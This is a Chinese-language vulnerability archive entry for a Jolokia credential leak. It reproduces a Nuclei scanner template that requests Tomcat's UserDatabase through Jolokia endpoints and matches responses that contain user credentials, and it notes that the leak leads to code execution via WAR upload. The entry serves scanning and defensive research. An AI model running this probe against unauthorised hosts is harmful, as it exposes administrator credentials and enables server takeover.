---
title: 'jolokia-tomcat-creds-leak: Jolokia <= 1.7.1 Information Leakage'
cve: ''
severity: 高危
type: ''
vendor: apache
product: Jolokia
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/jolokia/jolokia-tomcat-creds-leak.yaml
biupoc_url: https://poc.biu.life/ti/NIJKlA0DPOXiLJB86Uzmn5XaH9_r-ykGavKAIaKwJInUTb3IGv9IVJsx7mmpE0a2Xohk6E00uRjJalHRhzPdDchUrOcZXBKA4Nbv869reXWwYA
references:
- https://docs.escape.tech/documentation/reference/vulnerabilities/jolokia_tomcat_creds_leak/
- https://github.com/Lopseg/nuclei-c-templates/blob/main/jolokia-tomcat-creds-leak.yaml
- https://github.com/laluka/jolokia-exploitation-toolkit
- https://jolokia.org/changes-report.html
- https://github.com/rhuss/jolokia/releases
---

# jolokia-tomcat-creds-leak: Jolokia <= 1.7.1 Information Leakage

> 数据来源：[BiuPoC](https://poc.biu.life/ti/NIJKlA0DPOXiLJB86Uzmn5XaH9_r-ykGavKAIaKwJInUTb3IGv9IVJsx7mmpE0a2Xohk6E00uRjJalHRhzPdDchUrOcZXBKA4Nbv869reXWwYA) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Jolokia
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Tomcat's credential disclosure leading to Remote Code Execution via WAR upload.

## PoC

```yaml
id: jolokia-tomcat-creds-leak

info:
  name: Jolokia <= 1.7.1 Information Leakage
  author: pathtaga
  severity: critical
  description: Tomcat's credential disclosure leading to Remote Code Execution via WAR upload.
  tags: jolokia,tomcat,exposure,vuln
  reference:
    - https://github.com/laluka/jolokia-exploitation-toolkit/blob/main/exploits/info-leak-tomcat-creds.py
    - https://therealcoiffeur.github.io/c11011

http:
  - method: GET
    path:
      - "{{BaseURL}}/jolokia/read/Users:database=UserDatabase,type=UserDatabase"
      - "{{BaseURL}}/actuator/jolokia/read/Users:database=UserDatabase,type=UserDatabase"

    stop-at-first-match: true
    matchers-condition: and
    matchers:
      - type: status
        status:
          - 200

      - type: word
        part: body
        words:
          - '"mbean":"Users:database=UserDatabase,type=UserDatabase"'
          - '"users":'
        condition: and

      - type: word
        part: body
        words:
          - '"users":[]'
        negative: true
# digest: 4a0a00473045022100da943127b7ae9861849075ebe802fa2792285210da3f5203307ec1d43b09b262022074302171532ca33b1007612c1397f49717af9ff40eec6106d9a75b67b4c5e122:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_jolokia-tomcat-creds-leak-jolokia-1-7-1-information-leakage.yaml`](../../pocs/2025/2025_jolokia-tomcat-creds-leak-jolokia-1-7-1-information-leakage.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/jolokia/jolokia-tomcat-creds-leak.yaml
- https://docs.escape.tech/documentation/reference/vulnerabilities/jolokia_tomcat_creds_leak/
- https://github.com/Lopseg/nuclei-c-templates/blob/main/jolokia-tomcat-creds-leak.yaml
- https://github.com/laluka/jolokia-exploitation-toolkit
- https://jolokia.org/changes-report.html
- https://github.com/rhuss/jolokia/releases
